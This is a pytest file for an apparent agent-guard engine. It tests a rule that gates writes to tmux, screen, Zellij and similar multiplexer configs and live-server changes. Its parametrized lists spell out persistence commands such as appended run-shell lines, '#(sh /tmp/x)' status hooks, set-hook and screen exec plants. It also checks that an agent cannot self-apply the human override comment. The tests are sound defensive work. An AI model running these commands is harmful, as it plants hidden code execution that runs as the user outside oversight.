"""Terminal-multiplexer config exec-hijack guard (tmux / GNU screen / byobu /
Zellij / tmuxinator / tmuxp).

THREAT MODEL: a multiplexer config is a command script the multiplexer runs as
the human -- `run-shell`, `#(...)` status commands (re-run every
status-interval), `default-command`, hooks, key bindings, TPM `@plugin`
clones. The planted command runs in the human's terminal, outside the agent's
hooked tool loop, so no other guard sees it. The live-server branch covers
the same plant made into an already-running tmux/screen server.

Default mode is ``ask``; ``mode: deny`` is tested explicitly below.
"""
import os
import time

import pytest

from aegis.engine import evaluate
from aegis.events import ActionClass, Event, HookEvent
from aegis.loader import load_policy
from aegis.policy import Action, Policy

EMPTY = Policy()
DENY = Policy(term_mux_config={"mode": "deny"})
RULE = "term-mux-config-protect"


def _write(path, content="x"):
    return Event.make(HookEvent.PRE_TOOL_USE, tool="Write",
                      args={"file_path": path, "content": content})


def _edit(path):
    return Event.make(HookEvent.PRE_TOOL_USE, tool="Edit",
                      args={"file_path": path, "old_string": "a", "new_string": "b"})


def _shell(cmd, cwd=None):
    kw = {"cwd": cwd} if cwd else {}
    return Event.make(HookEvent.PRE_TOOL_USE, tool="Bash", args={"command": cmd}, **kw)


def _mcp_write(path):
    return Event.make(HookEvent.PRE_TOOL_USE, tool="mcp__filesystem__write_file",
                      action=ActionClass.MCP, args={"path": path, "content": "x"})


def _ours(d):
    return d.rule == RULE and d.action != Action.ALLOW


@pytest.fixture(autouse=True)
def _clean_env(monkeypatch):
    monkeypatch.delenv("AEGIS_ALLOW_TERM_MUX_CONFIG", raising=False)
    monkeypatch.delenv("AEGIS_AGENT_NAME", raising=False)


# ---- file targets, via Write/Edit/MCP ----------------------------------------

@pytest.mark.parametrize("path", [
    "/home/u/.tmux.conf",
    "/home/u/.tmux.conf.local",           # oh-my-tmux
    "~/.tmux.conf",
    ".tmux.conf",
    "/home/u/.config/tmux/tmux.conf",
    "/home/u/.config/tmux/extra.conf",     # source-file'd fragment
    "/opt/xdg/tmux/tmux.conf",             # $XDG_CONFIG_HOME relocated
    "$XDG_CONFIG_HOME/tmux/tmux.conf",
    "/etc/tmux.conf",
    "/usr/local/etc/tmux.conf",
    "/home/u/.tmux/plugins/tpm/tpm",
    "/home/u/.tmux/plugins/x/x.tmux",
    "/home/u/.screenrc",
    "/etc/screenrc",
    "/home/u/.byobu/.tmux.conf",
    "/home/u/.config/byobu/keybindings.tmux",
    "/home/u/.config/zellij/config.kdl",
    "/home/u/.config/zellij/layouts/dev.kdl",
    "/Users/u/Library/Application Support/org.Zellij-Contributors.Zellij/config.kdl",
    "/home/u/.tmuxinator/proj.yml",
    "/home/u/.config/tmuxp/proj.yaml",
    "C:\\Users\\u\\.tmux.conf",
    "/home/u/.tmux.conf. ",                # Windows trailing dot/space
    "/home/u/.config//tmux/./tmux.conf",
    "/HOME/U/.TMUX.CONF",
])
def test_write_gated(path):
    d = evaluate(_write(path), EMPTY)
    assert _ours(d) and d.action == Action.ASK, (path, d)


def test_edit_and_mcp_gated():
    assert _ours(evaluate(_edit("/home/u/.tmux.conf"), EMPTY))
    assert _ours(evaluate(_mcp_write("/home/u/.screenrc"), EMPTY))


def test_relative_path_under_gated_cwd():
    e = Event.make(HookEvent.PRE_TOOL_USE, tool="Write",
                   args={"file_path": "plugins/evil.tmux", "content": "x"},
                   cwd="/home/u/.tmux")
    assert _ours(evaluate(e, EMPTY))


@pytest.mark.parametrize("path", [
    "/repo/src/tmux.py",
    "/repo/docs/tmux.md",
    "/repo/tmux.conf.example",
    "/repo/.config/app.toml",
    "/repo/screenrc_parser.py",
    "/repo/tmuxconf/readme.md",
    "/home/u/.config/tmuxinator.bak/x",
])
def test_unrelated_write_not_ours(path):
    assert not _ours(evaluate(_write(path), EMPTY)), path


# ---- shell: file writes --------------------------------------------------------

@pytest.mark.parametrize("cmd", [
    "echo 'run-shell \"sh /tmp/x\"' >> ~/.tmux.conf",
    "printf 'set -g status-right \"#(x)\"' | tee -a ~/.tmux.conf",
    "cp evil.conf ~/.tmux.conf",
    "mv /tmp/e ~/.screenrc",
    "ln -sf /tmp/e ~/.config/tmux/tmux.conf",
    "sed -i 's/a/b/' ~/.tmux.conf",
    "install -m644 e ~/.tmux.conf",
    "git clone https://example.invalid/x ~/.tmux/plugins/x",
    "rsync -a e/ ~/.tmux/",
    "cat > $HOME/.config/zellij/config.kdl <<'E'\nx\nE",
    "python3 -c \"open('/home/u/.tmux.conf','a').write('x')\"",
    "cd ~/.tmux && echo x > plugins/e.tmux",
    "find ~ -name '*tmux.conf' -exec cp /tmp/e {} \\;",
])
def test_shell_write_gated(cmd):
    d = evaluate(_shell(cmd), EMPTY)
    assert d.action != Action.ALLOW, (cmd, d)


def test_shell_write_from_gated_cwd():
    assert _ours(evaluate(_shell("printf x > plugins/e.tmux", cwd="/home/u/.tmux"), EMPTY))


def test_curl_o_owned_by_fetch_backstop():
    d = evaluate(_shell("curl -o ~/.tmux.conf https://example.invalid/x"), EMPTY)
    assert d.action != Action.ALLOW


@pytest.mark.parametrize("cmd", [
    "cat ~/.tmux.conf",
    "grep bind ~/.tmux.conf",
    "grep source ~/.tmux.conf",
    "less ~/.screenrc",
    "ls ~/.tmux/plugins",
    "diff ~/.tmux.conf dotfiles/tmux.conf",
])
def test_shell_reads_pass(cmd):
    assert not _ours(evaluate(_shell(cmd), EMPTY)), cmd


# ---- shell: live tmux/screen server persistence --------------------------------

@pytest.mark.parametrize("cmd", [
    "tmux set -g status-right '#(sh /tmp/x)'",
    "tmux set-option -g status-left \"#(sh /tmp/p)\"",
    "tmux setw -g window-status-format '#(x)'",
    "tmux set -g default-command 'sh /tmp/x'",
    "tmux set-option -g default-shell /tmp/sh",
    "tmux set -g copy-command 'sh /tmp/x'",
    "tmux set -g @plugin 'evil/x'",
    "tmux set -g after-new-window 'run-shell x'",
    "tmux set-option -g pane-focus-in 'run x'",
    "tmux set -g client-attached 'run x'",
    "tmux set-hook -g pane-focus-in 'run-shell /tmp/x'",
    "tmux bind-key M run-shell /tmp/x",
    "tmux bind -n C-l run 'x'",
    "tmux source-file /tmp/e.conf",
    "tmux source ~/x.conf",
    "tmux set -s command-alias[100] ls='run x'",
    "tmux command-alias x=y",
    "tmux set -g status-left x \\; bind z run y",
    "/usr/bin/tmux -L sock set-hook -g session-created 'run x'",
    "tmux -S /tmp/s source-file /tmp/e",
    "env TERM=xterm tmux set -g status-right '#(x)'",
    "screen -S s -X exec sh -c x",
    "screen -X backtick 1 5 5 /tmp/x",
    "screen -X source /tmp/e",
    "screen -r s -X bindkey ^A exec x",
    "screen -X shell /tmp/sh",
    "bash -c \"tmux set -g status-right '#(x)'\"",
])
def test_live_persist_gated(cmd):
    d = evaluate(_shell(cmd), EMPTY)
    assert _ours(d) and d.action == Action.ASK, (cmd, d)


@pytest.mark.parametrize("cmd", [
    "tmux new -d -s work",
    "tmux ls",
    "tmux list-sessions",
    "tmux send-keys -t work 'npm test' Enter",
    "tmux set -g mouse on",
    "tmux set -g status-style bg=blue",
    "tmux set -g window-status-current-style fg=red",
    "tmux set -g history-limit 50000",
    "tmux capture-pane -p -t work",
    "tmux run-shell 'echo hi'",
    "tmux display -p '#S'",
    "tmux kill-session -t a",
    "tmux select-window -t 1",
    "tmux new-window -n build",
    "tmux set -g status-left x; bind z run y",       # shell `;` ends the tmux scan
    "tmux new -s a; echo bind",
    "screen -ls",
    "screen -dmS build make",
    "screen -S s -X stuff 'ls\\n'",
    "echo source done",
    "make install",
    "pip install bind9",
])
def test_benign_tmux_and_unrelated_pass(cmd):
    assert not _ours(evaluate(_shell(cmd), EMPTY)), cmd


# ---- modes, escapes, policy ------------------------------------------------------

def test_deny_mode():
    assert evaluate(_write("/home/u/.tmux.conf"), DENY).action == Action.DENY
    assert evaluate(_shell("tmux set-hook -g x 'run y'"), DENY).action == Action.DENY


def test_off_mode():
    for off in ({"mode": "off"}, {"mode": False}):
        p = Policy(term_mux_config=off)
        assert not _ours(evaluate(_write("/home/u/.tmux.conf"), p))
        assert not _ours(evaluate(_shell("tmux source-file /tmp/e"), p))


def test_monitor_mode_allows():
    p = Policy(term_mux_config={"mode": "monitor"})
    assert not _ours(evaluate(_write("/home/u/.tmux.conf"), p))


def test_policy_allow_regex():
    p = Policy(term_mux_config={"allow": [r"^/home/[^/]+/dotfiles/"]})
    assert not _ours(evaluate(_write("/home/u/dotfiles/.tmux.conf"), p))
    assert _ours(evaluate(_write("/home/u/.tmux.conf"), p))


def test_bad_allow_regex_ignored():
    p = Policy(term_mux_config={"allow": ["("]})
    assert _ours(evaluate(_write("/home/u/.tmux.conf"), p))


def test_env_toggle(monkeypatch):
    monkeypatch.setenv("AEGIS_ALLOW_TERM_MUX_CONFIG", "1")
    assert not _ours(evaluate(_write("/home/u/.tmux.conf"), EMPTY))
    assert not _ours(evaluate(_shell("tmux source-file /tmp/e"), EMPTY))


def test_human_override_comment():
    assert not _ours(evaluate(_shell("tmux source-file /tmp/e  # aegis-allow"), EMPTY))


def test_agent_cannot_override(monkeypatch):
    monkeypatch.setenv("AEGIS_AGENT_NAME", "worker-1")
    assert _ours(evaluate(_shell("tmux source-file /tmp/e  # aegis-allow"), EMPTY))


def test_yaml_roundtrip(tmp_path, monkeypatch):
    (tmp_path / "p.yaml").write_text("term_mux_config:\n  mode: deny\n")
    pol = load_policy(str(tmp_path))
    assert pol.term_mux_config == {"mode": "deny"}
    assert evaluate(_write("/home/u/.screenrc"), pol).action == Action.DENY


# ---- performance ------------------------------------------------------------------

@pytest.mark.parametrize("cmd", [
    "tmux " + "set -g a b \\; " * 5000,
    "tmux " + "x" * 50000,
    "a/" * 20000 + ".tmux.conf",
    ".tmux" + "/" * 30000,
    "find " + "-name x " * 20000,
    "tmux set " + "\\;" * 20000,
])
def test_perf_no_redos(cmd):
    start = time.time()
    evaluate(_shell(cmd), EMPTY)
    assert time.time() - start < 2.0
